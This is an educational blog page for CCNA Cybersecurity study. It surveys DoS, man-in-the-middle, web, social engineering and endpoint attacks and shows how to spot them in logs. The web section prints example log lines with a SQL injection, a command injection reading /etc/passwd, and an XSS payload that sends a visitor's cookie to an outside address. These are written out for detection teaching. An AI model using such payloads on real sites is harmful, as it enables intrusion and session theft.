+++
title = "CCNA Cybersecurity 6 - Attacks, from phishing to DDoS"
description = "Recognise network, web, social engineering and endpoint attacks by what they look like, then find four of them in two logs."
date = '2026-12-29T06:00:00Z'
draft = false
in_search_index = true

[taxonomies]
categories = ["Cybersecurity"]
tags = ["CCNA Cybersecurity", "Cisco", "Security"]

[extra]
search_title = "DDoS, SQL injection and phishing: CCNA Cybersecurity"
keycap = "DDoS"
author = 'Aito Nakajima'
series = "CCNA Cybersecurity"
area = "Monitoring"
+++

Attacks have names because they have shapes. Learn what each one looks like from the outside, in a log or a capture, and you can tell them apart quickly.

**Exam topics:** 2.5 network attacks, 2.6 web application attacks, 2.7 social engineering, and 2.8 endpoint-based attacks.

## Network attacks

| Attack | What happens | What you'd see |
| --- | --- | --- |
| **Denial of service** (DoS) | One source, or a few, uses up a server or its link | A flood from one address, and users who can't get in |
| **Distributed denial of service** (DDoS) | Many computers do it together, often a **botnet** of infected ones | A flood from thousands of addresses, so blocking one does nothing |
| **Man-in-the-middle** | The attacker gets between two sides, then reads or changes what passes | Two MAC addresses claiming one IP address, or a certificate warning |
| **Protocol-based** | The attacker misuses how a protocol works | Half-open connections, or replies that nobody asked for |

There are three ways to flood something:

| Kind | Uses up | Example |
| --- | --- | --- |
| **Volume-based** | The link | More UDP traffic than the connection can carry |
| **Protocol-based** | Tables in servers and firewalls | A **SYN flood**, which starts connections and never finishes them |
| **Application-layer** | The app itself | Thousands of searches that make a database work hard |

An application-layer attack can be small in bytes. Each request looks real, so it's harder to spot.

**ARP spoofing** is a man-in-the-middle attack on a local network. ARP has no way to check who's telling the truth. The attacker says "the gateway's IP address is at my MAC address", and traffic comes to them first.

## Web application attacks

All three of these come from trusting what a user typed.

| Attack | What goes in | Where it runs | Who gets hurt |
| --- | --- | --- | --- |
| **SQL injection** | Pieces of SQL | The database | The site and everyone in its database |
| **Command injection** | Operating system commands | The web server | The server |
| **Cross-site scripting** (XSS) | A script | Another visitor's browser | The visitor |

In a log, look for characters that a normal visitor wouldn't type:

```text
GET /products?id=7' OR '1'='1
GET /status?host=127.0.0.1;cat /etc/passwd
GET /search?q=<script>document.location='http://198.51.100.173/'+document.cookie</script>
```

The first adds SQL that's always true, to get every row. The second ends one command and starts another. The third sends a visitor's cookie to the attacker.

Real logs write those characters as codes, because web addresses can't hold them all. This is called URL encoding:

| Code | Means | Code | Means |
| --- | --- | --- | --- |
| `%20` | space | `%3C` | `<` |
| `%27` | `'` | `%3E` | `>` |
| `%22` | `"` | `%3B` | `;` |

XSS comes in three kinds. **Stored** is saved on the site, such as in a comment, and hits everyone who reads it. **Reflected** is in a link, and comes straight back in the page. **DOM-based** happens inside the page's own JavaScript.

The status code helps you to judge whether it worked. A `403` was blocked. A `200` with a much bigger answer than usual is a bad sign.

## Social engineering

These attacks are on people.

| Attack | How it comes |
| --- | --- |
| **Phishing** | An email, often with a link or an attachment |
| **Spear phishing** | The same, written for one person or team |
| **Vishing** | A phone call |
| **Smishing** | A text message |
| **Pretexting** | A made-up story, such as "I'm from IT and need your password" |

Generative AI makes each of these more convincing:

| Before | With generative AI |
| --- | --- |
| Bad spelling gave it away | The writing is clean, in any language |
| One message sent to everybody | Each message fits the person, using what's public about them |
| A stranger's voice on the phone | A **cloned voice** that sounds like your manager |
| A stolen photo | A made-up face, or a fake video call |

So checking for spelling mistakes isn't enough. Check the request through another way in, such as calling the person back on a number that you already have. Be careful with anything urgent that's about money, passwords or gift cards.

## Attacks on endpoints

| Attack | What it does |
| --- | --- |
| **Buffer overflow** | Sends more data than a program set aside space for. The extra overwrites other memory, and can crash the program or run the attacker's code. |
| **Malware** | Any software that's made to do harm |
| **Ransomware** | Encrypts files and asks for money. Some groups also steal the files first, and threaten to publish them. |
| **Command and control** (C2) | How an attacker talks to a computer they've infected, to send it orders and get data back |

Some kinds of malware by how they spread or hide:

| Kind | What makes it different |
| --- | --- |
| **Virus** | Attaches to a file, and spreads when someone opens it |
| **Worm** | Spreads by itself over the network |
| **Trojan** | Looks like something you want |
| **Rootkit** | Hides itself, and what it's doing, from the operating system |

C2 traffic often **beacons**: the infected computer makes a small connection out at regular times, asking for orders. It goes out because firewalls usually block connections coming in.

## Find failed logins in a log

Password guessing leaves many failures from one address. This counts them:

```bash
grep 'Failed password' secure | grep -oE 'from [0-9.]+' | sort | uniq -c
```

`grep -o` prints only the part that matches. `sort` puts the same ones together, and `uniq -c` counts them. A few failures are somebody's typing. Hundreds are an attack, and the next thing to look for is a success from the same address.

| | |
| --- | --- |
| Many passwords, one account | Brute force |
| One or two passwords, many accounts | **Password spraying**, which avoids locking any account |
| Pairs of names and passwords from another company's leak | **Credential stuffing** |

## Practice lab

{{ <rhel_lab id="ccnacbr-attacks" /> }}

## Test yourself

{{ <quiz id="ccnacbr-attacks" /> }}

## Sources

- CISA: [understanding DDoS attacks (PDF)](https://www.cisa.gov/sites/default/files/2024-03/understanding-and-responding-to-distributed-denial-of-service-attacks_508c.pdf), [social engineering and phishing](https://www.cisa.gov/news-events/news/avoiding-social-engineering-and-phishing-attacks) and [ransomware, and groups that steal files too](https://www.cisa.gov/stopransomware/ransomware-guide)
- OWASP: [SQL injection](https://owasp.org/www-community/attacks/SQL_Injection), [command injection](https://owasp.org/www-community/attacks/Command_Injection), [cross-site scripting](https://owasp.org/www-community/attacks/xss/) and [buffer overflow](https://owasp.org/www-community/vulnerabilities/Buffer_Overflow)
- FBI: [how criminals use generative AI](https://www.ic3.gov/PSA/2024/PSA241203)
- MITRE ATT&CK: [adversary-in-the-middle](https://attack.mitre.org/techniques/T1557/), [brute force](https://attack.mitre.org/techniques/T1110/) and [command and control](https://attack.mitre.org/tactics/TA0011/)

Next: [certificates, encryption and evasion](@/blog/2026/ccna_cybersecurity_certificates.md).
